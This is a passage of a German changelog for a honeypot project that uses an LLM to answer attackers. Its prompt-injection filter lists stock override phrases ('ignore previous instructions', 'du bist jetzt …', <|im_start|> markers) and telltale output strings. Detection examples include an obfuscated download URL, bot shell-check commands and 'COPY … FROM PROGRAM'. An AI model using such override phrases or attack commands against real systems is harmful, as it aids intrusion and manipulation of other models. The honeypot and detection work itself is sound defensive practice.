- **Scanner-Kennzeichen** nur noch über AS-Namen bzw. geprüftes rDNS, nicht über den User-Agent; wer Befehle ausführt oder nachlädt, fällt nie aus Blockliste und AbuseIPDB-Meldung.
- **Hive:** teure Auswertungen (lange Zeiträume) laufen begrenzt parallel und werden zwischengespeichert; Login-Drossel je IPv6-/64 und Benutzername; Passwortprüfungen bei Passwortwechsel und Sicherung mit Versuchszähler; Symlink-Prüfung für Cowrie-Dateien; Erwähnungen wie `@everyone` in Webhook-Meldungen entschärft; Grenzen für Live-Verbindungen und Wiederherstellung.
- **Pi:** Updates auf ältere Versionen werden abgelehnt; die Netzsperre wird in einem Schritt gesetzt und wirkt nach einem Update sofort.
- **Release-Workflow:** Schreibrechte nur je Job, Actions per Commit-SHA festgelegt.
- `install.sh` bindet die UI nur an private Adressen.

## [0.7.0-beta.3] – 2026-11-18

### Neu
- **Antworten der KI sichtbar:** Liefert der Honeypot eine Antwort des Sprachmodells aus, entsteht ein Ereignis „KI-Antwort“ (Eingabe, Antwort, ob aus dem Zwischenspeicher). Angriffe tragen dann die Plakette „beantwortet durch KI“ und zeigen die Antworten aufklappbar; im Angriffe-Tab filtert der Knopf „Beantwortet durch KI“ (Suche `ki:ja`). Auch im Angreifer-Profil, im Angriffsbericht (auch als Text) und in der Angriffskette (violett gepunktet). Der Text des Modells wird nicht als Befehl ausgewertet.
- **Schutz vor Prompt-Injection:** Eingaben, die sich an ein Sprachmodell richten („ignore previous instructions“, „du bist jetzt …“, Rollen-Marker wie `<|im_start|>`, längerer Fließtext statt Befehl), gehen gar nicht erst an das Modell; der Angreifer bekommt die statische Antwort. Die übrigen Eingaben stehen für das Modell zwischen zufälligen Markierungen und gelten ausdrücklich als Daten. Antworten, die sich verraten („As an AI“, „honeypot“, „system prompt“ …), werden verworfen und nicht gespeichert. Die Einstellungen zeigen, wie oft beides geschah. Neues Muster **„KI-Manipulation“** (MITRE ATLAS AML.T0051).
- **Zeitraum frei wählbar:** Neben 24 Std, 7 und 30 Tagen über „Eigener …“ eine beliebige Zahl Tage, Wochen oder Monate (bis drei Jahre), auf allen Seiten mit Zeitraum und im Angriffe-Tab. Reicht der Zeitraum über die Aufbewahrung der Rohdaten hinaus, steht ein Hinweis daneben. Lange Zeiträume werden in Wochen zusammengefasst.
- **Kachel „Nachladeversuche“ statt „Downloads“:** Die alte Kachel zählte nur Downloads über Cowrie. Die gibt es nur, wenn Cowrie ins Internet darf (Docker mit `ALLOW_DOWNLOADS=1`, auf dem Pi nie), deshalb stand sie meist auf 0, obwohl Angreifer etwa über die Docker-API `wget` oder `curl` aufriefen. Jetzt zählt sie jeden Befehl mit Download-Adresse, über alle Dienste; ein Klick zeigt die Angriffe dazu (Suche `nachladen:ja`). Die Stufe „Datei nachgeladen“ bleibt echten Downloads vorbehalten.
- **„Mehr anzeigen“** für die kurzen Listen in Analyse, Erkenntnisse und Zugangsdaten (Werkzeuge, Indikatoren, Fingerabdrücke, Lücken, Kampagnen, Familien, Wiederkehrer, Kombinationen, Benutzernamen, Passwörter, Befehle, Pfade, Clients u. a.).

### Behoben
- **Nachlade-Adresse nur „http://ex“:** Angreifer verschleiern Adressen mit Backslashes (`http://ex\am\ple.org/x.sh`); die Erkennung brach beim ersten Backslash ab. Jetzt wird die ganze Adresse erkannt; vorhandene Zähler werden beim Start einmal neu gezählt.
- **Zeitstreifen eines Angriffs endete vorzeitig:** Bei Angriffen mit mehr als 400 Ereignissen zeigte der Streifen nur den Anfang. Jetzt wird er ausgedünnt und reicht bis zum Ende; Befehle, Downloads und KI-Antworten behalten immer ihren Strich.
- „Ältere laden“ und andere ausgeblendete Knöpfe waren trotzdem sichtbar.
- **Antworten vom Sprachmodell scheiterten oft mit „KI-Antwort nicht lesbar: leere Antwort“.** Ursache war eine Zeitüberschreitung: OpenRouter meldet sofort „OK“ und liefert die Antwort erst später; nach 12 Sekunden brach der Hive ab und hielt das für eine leere Antwort. Jetzt entsteht die Antwort im Hintergrund (bis 90 Sekunden). Der Angreifer wartet höchstens 10 Sekunden und bekommt sonst wie bisher die statische Antwort; die fertige Antwort wird gespeichert und gilt ab dem nächsten gleichen Befehl. Gleiche Anfragen gleichzeitig kosten nur einen Modellaufruf. Fehlermeldungen nennen die Ursache („Modell zu langsam“, „nicht erreichbar“).

### Geändert
- **Datenschutz:** Bei unbekannten Web-Pfaden geht an das Sprachmodell nicht mehr die Host-Angabe des Angreifers (meist die öffentliche IP des Anschlusses) und kein User-Agent, sondern der eigene Hostname. Dadurch greift der Zwischenspeicher auch, wenn verschiedene Scanner denselben Pfad abfragen.

## [0.7.0-beta.2] – 2026-11-17

### Behoben
- CI: Tests der Sprachmodell-Antworten im Honeypot meldeten unter dem Race-Detector einen Wettlauf (nur Testcode, das Programm war nicht betroffen).

### Geändert
- Interne Arbeitsdokumente (Prüfberichte, Protokolle, Vorschläge) liegen nicht mehr im Repository. Hinweise für Mitentwickler zum Windows-Virenscanner stehen jetzt in `docs/ENTWICKLUNG.md`.

## [0.7.0-beta.1] – 2026-11-17

**Update:** Raspberry Pi per Knopf (System → Updates, Kanal „Vorabversionen“), kein neues Image nötig; die neuen Dienste unter Einstellungen → Ports und Modi über „Port hinzufügen“ ergänzen. Docker: `sh update.sh`, danach `sudo sh tools/firewall.sh`.

### Neu
- **Muster „Honeypot-Prüfung“:** Erkennt Testreihen, mit denen Bots nach dem Login prüfen, ob die Shell echt ist (Marker wie `check_<hash>_small_math`, Rechnen mit `$((…))`, Subshell-Test `v=outer; (v=inner; …)`, Quoting-Test, `echo dGVzdA== | base64 -d`). MITRE T1497.001. Die Analyse zeigt, wie viele Angreifer danach weitermachten (Tarnung gehalten) und wie viele abbrachen.
- **Krypto-Wallets und Mining-Pools** werden aus Miner-Befehlen und Docker-`create` herausgezogen (Monero, Bitcoin, Ethereum; Pools aus `stratum+tcp://` und `-o host:port`). Neue Top-Listen `wallet` und `pool`; **Kampagnen auch über gleiche Wallet**.
- **Exploits ohne CVE-Zuordnung:** Die Analyse listet Router-/IoT- und Web-Exploits, für die es noch keine CVE-Regel gibt, mit den häufigsten Pfaden als Vorlage für neue Regeln.
- **Mirai-Liste:** Zugangsdaten aus der bekannten Mirai-Liste sind gekennzeichnet; die Seite Zugangsdaten zeigt ihren Anteil.
- **Sechs neue Dienste**, zunächst ausgeschaltet (Einstellungen → Ports und Modi; Docker-Ports schon freigegeben): **ADB** 5555 (Shell-Befehle und Datei-Ablagen), **MQTT** 1883 (Anmeldung, Themen, Nachrichten), **PostgreSQL** 5432 (Anmeldung, schwache Standardpasswörter werden zum Schein angenommen, danach Abfragen wie `COPY … FROM PROGRAM`), **Elasticsearch** 9200, **Ollama/KI-API** 11434 (Prompts, Modell-Downloads, OpenAI-kompatibel), **Kubernetes** 6443 und Kubelet 10250 (Pods, `exec`, `/run`; mit oder ohne TLS). Alle mit Tarpit- und Hybrid-Modus. `tools/attack_sim.py --new-services` testet sie.
- **Blockliste zum Abonnieren** (Einstellungen): eine Adresse mit Token, die eine Firewall im Heimnetz regelmäßig abruft (OPNsense/pfSense „URL Table“). Zeitraum und Mindeststufe wählbar; nie enthalten sind eigene Netze, private Adressen, Angreifer nur über UDP und auf Wunsch Forschungsscanner. Ergebnis 10 Minuten zwischengespeichert.
- **Nachgeladene Dateien untersuchen** (Angriffsbericht → „Datei untersuchen“): Dateityp, Architektur, UPX-Packung, eingebettete Adressen, IPs, Wallets und erkannte Muster. Die Datei wird nur gelesen, nie ausgeführt oder ausgeliefert.
- **Weitere Sensoren mit eigenem Token** (Einstellungen): Jeder Sensor bekommt ein eigenes, an seinen Namen gebundenes Token (nur einmal angezeigt, nur als Hash gespeichert, einzeln widerrufbar). Für entfernte Sensoren gehört die Sensor-API hinter ein VPN.

- **Antworten vom Sprachmodell für Unbekanntes** (Einstellungen): Kennt die Telnet-Shell einen Befehl nicht oder der Web-Honeypot einen Pfad nicht, erzeugt ein Sprachmodell eine glaubwürdige Antwort; gegen Bots, die die Shell mit Testbefehlen prüfen. Jede OpenAI-kompatible Schnittstelle, lokal oder im Internet (OpenRouter …), eigene Angaben oder die der KI-Auswertung. Jede Antwort wird gespeichert (gleiche Eingabe, gleiche Antwort, nur einmal Kosten); Grenzen je Stunde und je Angreifer; bei Fehlern, Zeitüberschreitung (12 s) oder erreichter Grenze antwortet der Honeypot statisch wie bisher. Der Honeypot fragt den Hive, nie selbst das Internet (Netzsperre bleibt).
- **Neue Seite „Erkenntnisse“:** Angriffsfamilien (Angriffe mit ähnlicher Befehlsfolge, „neu“ in den letzten 24 Stunden, Ausreißer), „Erstmals gesehen“ (Passwörter, Befehle, Pfade, Fingerabdrücke, Wallets … die es vorher nie gab), Wiederkehrer und „Erkunden → Angreifen“ (seltener Fingerabdruck erst beim Abtasten, dann bei einem Angriff einer anderen IP).
- **Spitzen-Warnung** (Benachrichtigungen): Meldung, wenn ein Dienst in der letzten Stunde ein Vielfaches seines üblichen Aufkommens hat.
- **Suchsprache** auf der Seite Angriffe, z. B. `service:ssh stufe>=3 cmd:*wget* -scanner:ja`, mit **gespeicherten Suchen**. Freier Text sucht wie bisher.
- **Wie Shodan dich sieht** (System): fragt Shodan InternetDB nach der öffentlichen Adresse ab und zeigt offene Ports, Software, Lücken und ob Shodan das Gerät als Honeypot führt.

### Sicherheit
- **Blockliste und AbuseIPDB gegen gefälschte Ereignisse geschützt:** Sensoren mit eigenem Token speisen beides erst, wenn du ihnen vertraust (Einstellungen → Weitere Sensoren); öffentliche DNS-Resolver und eine eigene Liste „Nie sperren“ sind immer ausgenommen; höchstens 300 neue Adressen je Stunde (einstellbar), darüber Warnung.
- **Docker:** Das interne Netz zwischen Honeypot und Hive heißt jetzt `hv-ingest` und darf die NAS nicht erreichen; mit `ALLOW_DOWNLOADS=1` darf nur noch Cowrie ins Internet. **Nach dem Update `sudo sh tools/firewall.sh` ausführen.** `update.sh` legt die Netze dafür bei Bedarf neu an.
- **Leserolle** sieht keine Adressen von ntfy oder Webhooks mehr in Fehlermeldungen und kann keine Abfragen bei Dritten oder Probenanalysen mehr auslösen.
- Honeypot-Parser auf 32 Bit abgesichert, Speicher erst bei eintreffenden Daten; Sprachmodell-Antworten mit Tagesbudget, kürzeren Antworten und geprüftem Content-Type; Probenanalyse, „Erstmals gesehen“ und Angriffsfamilien zwischengespeichert und nie parallel; reservierte Ports 8088/8089 (Pi auch 22/23); zusätzliche systemd-Härtung des Honeypots auf dem Pi.
- **Behoben:** Der Honeypot ließ sich für den 32-Bit-Pi (armv7) nicht bauen.

### Geändert (Erkenntnisse)
- **Seite „Erkenntnisse“ neu gestaltet:** Lagebericht „Was ist neu“ mit Filter nach Art (neue Familien, Erstmaliges, Wiederkehrer, Erkunden → Angreifen, Spitzen), Familien als Rangliste zum Aufklappen, Wiederkehrer als Kalenderstreifen und Scanner→Angreifer-Paare.

### Bewusst nicht umgesetzt
- **Alle Ports mitschneiden (Teleskop)** und **passive Betriebssystem-Erkennung**: Beides braucht entweder Umleitungsregeln, die ein root-Dienst laufend nachführen müsste, oder Raw-Sockets, mit denen ein übernommener Honeypot die Ausgangssperre umgehen könnte. Dazu erzeugt ein einziger Komplett-Scan zehntausende Ereignisse (SD-Karte). Sicherheit geht vor.

### Geändert
- **Analyse neu gestaltet:** Muster nach Phasen (Erkundung bis Ziel) mit Schwere, MITRE und Verlauf; Werkzeuge in vier Gruppen; Indikatoren (Nachlade-Adressen, Wallets, Pools); wiedererkannte Werkzeuge über Fingerabdrücke; Kampagnen und Honeypot-Prüfungen laden nach, die Seite erscheint dadurch schneller.
- **Zugangsdaten neu gestaltet:** Kennzahlen zur Vielfalt, Aufbau der Passwörter (Zeichenarten, Länge), Ranglisten mit Kennzeichen, Befehle nach Dienst, HTTP-Pfade nach Zweck (z. B. KI/MCP, VPN, Kamera), Art der User-Agents.
- **Tarpit neu gestaltet:** große Kennzahl mit Vergleichen und Verlauf, **Zeitleiste der zehn hartnäckigsten Angreifer**, Anteil je Port, Verteilung der Haltedauer.
- Beim ersten Start werden die Top-Listen einmal neu gezählt, damit Honeypot-Prüfungen, Wallets und Pools auch für ältere Ereignisse erscheinen.

## [0.6.1-beta.2] – 2026-11-17

### Neu
- **Anmelderegel von Cowrie in den Einstellungen** (Einstellungen → SSH und Telnet): „erst nach mehreren Versuchen“ mit wählbarem Bereich (1–20 je IP) oder „jede Kombination sofort“. Auf dem Raspberry Pi übernimmt ein kleiner Systemdienst (`hivornet-cowrie-config`) die Änderung und startet Cowrie neu; ein neues Image ist dafür nicht nötig. Im Docker-Betrieb steht die Regel in `.env` (`COWRIE_AUTH_CLASS`, `COWRIE_AUTH_PARAMS`), die Einstellungen zeigen sie an.
- **Update per Knopf bringt jetzt auch Systemdateien mit** (Raspberry Pi): systemd-Dienste, Skripte unter `/usr/local/sbin` und Systembenutzer kommen aus dem Programmpaket. Das gilt schon für dieses Update: Auch ältere Pis übernehmen beim Update auf 0.6.1-beta.2 die neuen Dienste, die SSH-Reparatur für Port 22 und die Anmelderegel (2 bis 5 Versuche), ohne neu zu flashen. Einstellungen unter `/etc/hivornet` werden dabei nicht überschrieben.

## [0.6.1-beta.1] – 2026-11-17

### Behoben
- **Cowrie nahm jede SSH- und Telnet-Anmeldung schon beim ersten Versuch an** (mitgelieferte Benutzerliste mit `*:x:*`), woran geübte Bots den Honeypot erkennen. Jetzt gilt `AuthRandom`: Jede IP muss 2 bis 5 verschiedene Kombinationen probieren (zufällig), die erfolgreiche gilt für diese IP weiter. Docker: über Umgebungsvariablen, kommt mit dem Update. Raspberry Pi: in `/etc/hivornet/cowrie.cfg`, also mit dem neuen Image; ältere Images zeigen eine Warnung unter System mit der Anleitung zum Nachtragen.

### Geändert
- **Karten:** Die rote Linie eines Angreifers bleibt stehen, bis er 10 Minuten lang nichts mehr getan hat, und erscheint beim Öffnen von Dashboard und Live-Karte gleich für alle Angreifer der letzten 10 Minuten.
- **Angriffskette aktualisiert sich live** auf der Seite eines Angreifers und einer Sitzung: Bekannte Bubbles behalten Platz, Zoom und Auswahl bleiben, neue kommen mit kurzem Aufleuchten hinzu.

## [0.6.0-beta.1] – 2026-11-17

### Behoben
- **Web-UI springt nicht mehr:** Dashboard, Tarpit und System aktualisieren sich jetzt unauffällig im Hintergrund (neue Fassung unsichtbar aufbauen, dann an derselben Scrollstelle austauschen, kein „Lade …“). Das Dashboard aktualisiert sich nicht, solange die Karte hineingezoomt oder ein Angriff aufgeklappt ist. Auf der Seite Angriffe bleibt beim Herunterscrollen der gelesene Angriff stehen, während oben neue dazukommen.
- **Raspberry Pi: SSH (Port 22) blieb nach einem Stromausfall beim ersten Start dauerhaft zu.** Eine leere Host-Schlüsseldatei ließ Cowrie beim Start abbrechen, Telnet lief weiter. Vor jedem Start entfernt jetzt `hivornet-cowrie-keycheck` leere oder beschädigte Schlüssel; Cowrie erzeugt sie neu. Braucht ein neues Image (Sicherung exportieren, Image aufspielen, Sicherung einspielen).
- **Stufe „Befehle ausgeführt“ nur noch für echte Befehle:** nach einem angenommenen Login oder bei verändernden Befehlen (Redis `CONFIG SET`, `SLAVEOF`, Docker `create`/`exec` …). Protokoll-Abfragen von Forschungsscannern (Redis `PING`/`INFO`, FTP `AUTH TLS`, SMTP `EHLO`) sind Abtasten. Die Angriffskarte trennt „Befehle (ausgeführt)“ und „Protokoll-Befehle“. Alle Regeln an einer Stelle: `hive/einstufung.go`.
- **TLS-Handshakes an Klartext-Ports** (FTP, Redis, SMTP, Telnet, HTTP, MySQL …) sind keine Befehle und keine „Verschleierung“ mehr, sondern ein Ereignis `tls` mit `plain: true` und den Rohdaten (für Fingerabdrücke). Ältere Einträge erkennt der Hive ebenso.
- **Telnet: Befehle an der Login-Abfrage** (`enable`, `system`, `shell`, `sh`, `/bin/busybox …`) zählen nicht mehr als Benutzername und Passwort.
- **Getrennte Top-Listen:** SNMP-Community-Strings, SIP-Adressen und DNS-Abfragen stehen in eigenen Listen statt bei Zugangsdaten bzw. HTTP-Pfaden; IP-Adressen in SIP-Adressen werden ersetzt. Beim ersten Start werden die Top-Listen einmal nach den neuen Regeln neu gezählt.

### Geändert
- **Telnet-Honeypot:** Je Angreifer-IP gilt das dritte verschiedene Werkspasswort aus der bekannten Liste und bleibt danach für diese IP gleich, statt eines einzigen Passworts je Gerät.
- **Tarnung:** HTTP antwortet auf `OPTIONS` mit 405 und auf kaputte Anfragen mit 400 wie nginx; die MySQL-Thread-ID zählt je Verbindung hoch; Redis kennt `CONFIG GET` mit Mustern (auch `*`) und Abschnitte bei `INFO`.

### Neu
- **Warnung, wenn ein Dienst nicht lauscht:** Auf dem Raspberry Pi prüft der Hive jede Minute Cowrie-SSH und -Telnet und nennt bei einem kaputten Host-Schlüssel die Ursache; Ports, die der Honeypot nicht öffnen konnte, erscheinen ebenfalls als Warnung. System → Cowrie zeigt den Stand der Ports. `HIVE_COWRIE_PROBE` setzt die Ziele oder schaltet die Prüfung ab.
- **Automatische Meldung an AbuseIPDB** (standardmäßig aus, mit Probemodus): echte Angriffsversuche mit passender Kategorie und einem Kommentar ohne Passwörter, IP-Adressen und Hostnamen; nie eigene oder private Adressen, nie Angriffe nur über UDP, Forschungsscanner ausnehmbar; je IP höchstens eine Meldung im eingestellten Abstand, Tageslimit, Pause bei erschöpftem Kontingent. Protokoll, Kontingent und Fehler in den Einstellungen.
- **Forschungsscanner gekennzeichnet:** Angriffe von Shodan, Censys, Shadowserver und ähnlichen Diensten tragen ein Kennzeichen (erkannt am Netzbetreiber und User-Agent).
- **Köderdateien:** Der Web-Honeypot liefert `/.env`, `/.git/config`, `/robots.txt`, `/backup/` und `config.php.bak` mit glaubwürdigem Inhalt statt 404. Die Zugangsdaten darin sind erfunden und je Installation verschieden. Probiert sie jemand später bei FTP, MySQL, SMTP, Redis, Telnet oder SSH aus, erscheint das Muster **„Köder benutzt“** (Stufe mindestens „Login angenommen“, Benachrichtigung als schweres Muster).
- **Geräteprofile** (Einstellungen → Geräteprofil): Linux-Server, NAS oder Router/Kamera bestimmen Banner und Versionen aller Dienste; „Profil übernehmen“ schaltet dazu passende Dienste ein und setzt den Hostnamen. Bestehende Installationen behalten ihr Verhalten, bis ein Profil gewählt wird.
- **FTP mit Schein-Verzeichnis:** Anmeldung anonym und mit den Köder-Zugangsdaten, Verzeichnisse und Dateigrößen; `LIST`, `RETR` und `STOR` werden aufgezeichnet, Daten aber nie übertragen (keine Datenverbindung).
- **Docker-API** listet Container und Images.
- **Angriffskette** auf der Seite eines Angreifers und einer Sitzung: ein frei beweglicher Graph aus Bubbles (Ports, Anmeldungen, Exploits, Befehlsgruppen, Nachlade-Hosts, Dateien, Weiterleitungen), angeordnet nach Phasen von Erkundung bis Ziel, mit Pfeilen für die Reihenfolge und die Herkunft von Dateien. Verschieben, zoomen, Bubbles umsetzen; ein Klick zeigt Einzelheiten, MITRE-Techniken und Verbindungen; dazu der Hauptpfad in einer Zeile.
- **Fingerabdrücke:** JA3 und JA4 aus dem TLS-Handshake (HTTPS und Handshakes an Klartext-Ports), Reihenfolge der HTTP-Kopfzeilen, HASSH; am Angriff, im Bericht und in der Analyse.
- **Kampagnen** (Analyse): Angreifer mit gleicher Zugangsdatenliste oder gleicher Nachlade-Adresse werden zusammengefasst; gleiche Fingerabdrücke bei mehreren IPs zeigen dasselbe Werkzeug.
- **Bekannte Lücken und MITRE ATT&CK:** 16 Ausnutzungsversuche bekannter Lücken werden mit CVE-Nummer benannt (Log4Shell, PHPUnit, GPON, Huawei HG532 …); jedes Muster ist MITRE-ATT&CK-Techniken zugeordnet.
- **Angebliche Suchmaschinen-Bots** (Googlebot, Bingbot, Applebot, YandexBot) werden per Rückwärts- und Vorwärtsauflösung geprüft; gefälschte sind gekennzeichnet, echte nicht an AbuseIPDB gemeldet.
- **URLhaus und MalwareBazaar:** Nachlade-Adressen und Datei-Hashes im Bericht auf Knopfdruck nachschlagen (kostenloser Schlüssel von abuse.ch).
- **Ungewöhnliche Zugangsdaten** (nicht in gängigen Standard- und Werkslisten) sind in den Top-Listen markiert.
- **Wochenbericht** montags ab 8 Uhr über ntfy, Telegram oder Webhook (Einstellungen → Benachrichtigungen, mit Vorschau).
- **Eigene Netze:** Verbindungen aus privaten Adressen und aus einstellbaren Netzen gelten als „eigener Test“: gespeichert und auf der Seite Angriffe einsehbar, aber nicht in Kennzahlen, Top-Listen, Angreiferliste, „Gerade aktiv“ und Benachrichtigungen.

## [0.5.2-beta.1] – 2026-11-16

### Neu
- **Verschleierte Befehle werden entschlüsselt.** Base64 (auch verschachtelt und URL-sicher), Hex- und Oktal-Escapes sowie URL-Kodierung in Befehlen, Web-Anfragen und Daten werden automatisch aufgedeckt. Der Klartext erscheint auf der Angriffskarte („Entschlüsselt“) und im Angriffsbericht; Nachlade-Adressen darin landen bei den Nachlade-Adressen, in der Analyse und in der Suche, und die Angriffsmuster prüfen auch den entschlüsselten Inhalt. Neues Muster „Verschleierung“.
- **Gerade festgehaltene Angreifer im Tab Tarpit:** IP, Herkunft, Dienst und Port, Modus, seit wann, und eine mitlaufende Dauer. Der Honeypot meldet die Liste mit jedem Lebenszeichen (alle 10 Sekunden).
- **Live-Anzeige auf jeder Seite:** Oben rechts steht überall „LIVE · N aktiv · N im Tarpit“; beide Angaben sind Links zu den Angriffen bzw. zum Tarpit.
- **Kennzahlen im Dashboard anklickbar:** Verbindungen und Angreifer-IPs führen zu den Angriffen, Login-Versuche und Web-Anfragen zur gefilterten Einzelansicht, „Logins angenommen“ zu den Angriffen mit angenommenem Login, Downloads zu den Angriffen mit nachgeladener Datei.
- **Angriffe über längere Zeiträume:** 30 Tage, 90 Tage und „Alles“ (so weit die Aufbewahrung reicht). Bei sehr vielen Daten wertet der Hive die neuesten 500.000 Ereignisse aus und sagt das an.
- **Live-Karte:** Gerade aktive Angreifer bekommen eine rote Linie zum Honeypot, die stehen bleibt, solange sie etwas tun, und kurz nach ihrer letzten Verbindung verschwindet. Gilt auch für die Karte im Dashboard.

### Geändert
- **KI-Auswertung ausführlicher:** Die KI bekommt zusätzlich den zeitlichen Ablauf aller Ereignisse (gleiche Zeilen zusammengefasst) und die entschlüsselten Inhalte und antwortet gegliedert: Kurzfassung, Ablauf, Technik im Detail (jeder aufschlussreiche Befehl erklärt), Ziel und Schadsoftware, automatisiert oder von Hand, Indikatoren, Empfehlungen. Bei Einbrüchen bis etwa 900 Wörter. Die Antwort wird mit Überschriften und Listen dargestellt.
- Karte: Im Modus „Orte“ reagieren die Länder nicht mehr auf die Maus; die Punkte sind größer (mit Obergrenze) und leichter zu treffen.

## [0.5.1-beta.1] – 2026-11-15

### Neu
- **Erlaubte Hostnamen in der Web-UI.** Unter Einstellungen → Zugriff über Reverse-Proxy trägst du die Domain ein, unter der du die Web-UI über einen Reverse-Proxy aufrufst. Bisher ging das nur mit `HIVE_ALLOWED_HOSTS`, auf dem Raspberry Pi also gar nicht. Die Liste ergänzt `HIVE_ALLOWED_HOSTS` und gilt sofort; IP-Adressen und Heimnetz-Namen bleiben immer erlaubt.
- **Sitzungen** stehen jetzt unter Angriffe (dritter Umschalter neben „Gebündelt“ und „Einzelne Ereignisse“) statt im Benutzermenü.
- **Anmelde-Cookie automatisch nur über HTTPS**, wenn die Anmeldung über HTTPS kommt (direkt oder über einen Proxy mit `X-Forwarded-Proto: https`). `HIVE_COOKIE_SECURE=1` erzwingt es weiterhin immer.

## [0.5.0-beta.1] – 2026-11-15

### Neu
- **Neues Design der Web-UI.** Standardmäßig dunkel, Navigation in einer Kopfleiste, Benutzermenü oben rechts (Darstellung Dunkel/Hell/System, Einstellungen, Sitzungen, Protokolle, Abmelden). Alle Seiten nutzen dieselben Bausteine.
- **Dashboard neu aufgebaut:** sechs Kennzahlen mit Verlaufslinie und Vergleich zum Zeitraum davor (Logins angenommen und Downloads rot, sobald einer vorkommt), große Weltkarte, **Gerade aktiv** mit den Angreifern der letzten 15 Minuten (je IP eine Zeile mit Stufe, Art und Zugangsdaten, aufklappbar), Verlauf nach Dienst und Top-Listen. Die Live-Anzeige oben zeigt, wie viele Angreifer gerade aktiv und wie viele Verbindungen im Tarpit sind.
- **Seite „Angriffe“** (ersetzt den Live-Feed): Ereignisse einer IP werden zu Angriffen gebündelt (weniger als 15 Minuten Pause). Jede Karte zeigt Stufe (Abtasten, Versuche, Login angenommen, Befehle ausgeführt, Datei nachgeladen), vermutete Art (z. B. SSH-Brute-Force, Web-Scanner, IoT-Botnetz, Redis-Übernahme, Port-Scan), Zusammenfassung, Zeitstreifen, Zugangsdaten mit Anzahl, Pfade, Befehle, Nachlade-Adressen und erkannte Muster; aufklappbar mit den Ereignissen, gleichartige zusammengefasst. Filter nach Stufe und Dienst, Suche über alles, Zeitraum 1 Std/24 Std/7 Tage, Live-Aktualisierung. Die Einzelansicht bleibt als Umschalter erhalten und fasst Wiederholungen derselben IP zu einer Zeile mit Zähler zusammen.
- **Weltkarte:** Länder nach Anzahl der Angriffe eingefärbt, Orte als kleine Punkte; Zoom per Mausrad, Verschieben durch Ziehen, Regionen-Knöpfe (Europa, Asien, …) und Umschalter Länder/Orte/Beides. Gilt für Dashboard und Live-Karte.
- **Angreifer-Seite:** Kopf mit Herkunft, Netzbetreiber, höchster Stufe und Kennzahlen; darunter alle Angriffe dieser IP als Karten. Die Einzelereignisse sind eingeklappt.
- Zugangsdaten und Analyse: Ein Klick auf Benutzername, Passwort, Befehl, Pfad oder Angriffsmuster zeigt die Angriffe, in denen er vorkam.
- Live-Karte: Wiederholungen derselben IP zählen in der Laufliste hoch, statt neue Zeilen anzulegen.
- API: `/api/attacks`, `/api/stats/series`; `/api/events` kennt `from` und `to`.

## [0.4.0-beta.6] – 2026-11-15

### Geändert
- Weltkarte: Die Punkte der Angriffsherkunft sind deutlich kleiner (größter Punkt etwa 2 statt 5 Grad Radius), ebenso die Live-Pulse. Nahe Orte lassen sich unterscheiden und das Land darunter bleibt sichtbar.

### Behoben
- KI-Auswertung: „KI-Antwort nicht lesbar“ bei Antworten, die vom einfachsten Format abweichen. Gelesen werden jetzt auch Denkmodelle (`<think>`-Blöcke, `reasoning`-Felder), `content` als Liste, gestreamte Antworten und Ollamas eigenes Format. Die Token-Grenze steigt von 900 auf 4096, damit Denkmodelle nach dem Nachdenken noch antworten. Bleibt die Antwort leer oder unlesbar, nennt die Meldung den Grund: Fehlermeldung des Anbieters, Token-Grenze beim Nachdenken verbraucht, Webseite statt API (falsche Basis-Adresse) oder Inhaltsfilter.

## [0.4.0-beta.5] – 2026-11-15

### Neu
- Raspberry Pi: **Verwaltungsanschluss.** Ein USB-Netzwerkadapter (`eth1` … `eth9`, `enx…`) im Heimnetz macht die Web-UI von dort erreichbar, während der eingebaute Anschluss in einem eigenen Netz steckt (VLAN/DMZ; das FRITZ!Box-Gastnetz erlaubt keine Portfreigaben). `hivornet-firewall` lässt über den Adapter nur Port 8088 herein, sperrt dort alle neuen Verbindungen des Pi (außer DHCP, IPv6-Nachbarsuche und mDNS) und jede Weiterleitung zwischen den Anschlüssen. Die Netzsperre startet jetzt vor dem Netzwerk. Eine NetworkManager-Einstellung gibt der Route des Adapters niedrigeren Rang, damit Internet und Updates über das Gastnetz laufen. Die Web-UI zeigt unter System → Netzwerk den Adapter und den Stand der Sperre und warnt, wenn ein Adapter verbunden, aber nicht geschützt ist (auch auf älteren Images). Braucht ein neues Image.

## [0.4.0-beta.4] – 2026-11-15

### Neu
- **Sicherung über die Web-UI** (Einstellungen → Sicherung, nur Admins): Export aller Daten in eine verschlüsselte Datei (`.hvbak`) mit Einstellungen, Zusatzfunktionen samt API-Schlüsseln, Benutzern, Ereignissen, Angreifern, Statistiken und Berichten. Der Export verlangt das Admin-Passwort und verschlüsselt damit (AES-256-GCM in 1-MiB-Blöcken, Schlüssel per Argon2id; Änderungen, Abschneiden und Umsortieren fallen auf). Der Import verlangt dasselbe Passwort, prüft die Datenbank (Integrität, Schema-Version, Admin-Konto), hebt die bisherige Datenbank unter `backups/vor-wiederherstellung-…` auf und startet den Hive neu. Anmeldesitzungen und der Lesestand des Cowrie-Logs werden nicht übernommen.
- Raspberry Pi: Seite **Protokolle** in der Web-UI (nur Admins, nur lesen). Zeigt die Systemprotokolle der Hivornet-Dienste (Cowrie, Cowrie-Installation, Honeypot, Hive, Netzsperre, Updates) und das Installationsprotokoll des ersten Starts, auf Wunsch alle 5 Sekunden aktualisiert. Ein Bildschirm am Pi ist zur Fehlersuche nicht mehr nötig.
- Raspberry Pi: Die Cowrie-Installation meldet ihren Stand (läuft mit aktuellem Schritt, fertig, gescheitert bei Schritt X). Die Web-UI zeigt ihn unter System und im Hinweis auf dem Dashboard statt der allgemeinen Meldung „Cowrie-Log nicht gefunden“.
- CI: Neuer Test installiert Cowrie mit dem Skript des Pi-Images in Debian 13 und startet es mit der Befehlszeile aus `hivornet-cowrie.service`; SSH, Telnet und `cowrie.json` werden geprüft.

### Behoben
- Raspberry Pi: **Cowrie startete nach der Installation nicht** (`twistd: Unknown command: cowrie`). Cowrie 3.1.6 muss selbst als Paket installiert werden, sonst fehlt `cowrie/_version.py` und das Plugin wird stillschweigend ignoriert. Der Installer installiert es jetzt mit `pip install -e` und prüft am Ende, dass `twistd` das Plugin findet; klappt das nicht, gilt die Installation als gescheitert und wird stündlich wiederholt.
- Raspberry Pi: Beim ersten Start meldete `cloud-final.service` einen Fehler, obwohl die Installation geklappt hatte. vendor-data hatte den Installer schon ausgeführt (er löscht sich danach), und der zweite Anstoß aus user-data fand die Datei nicht mehr. Jetzt prüft der zweite Anstoß nur, ob die Installation fertig ist.
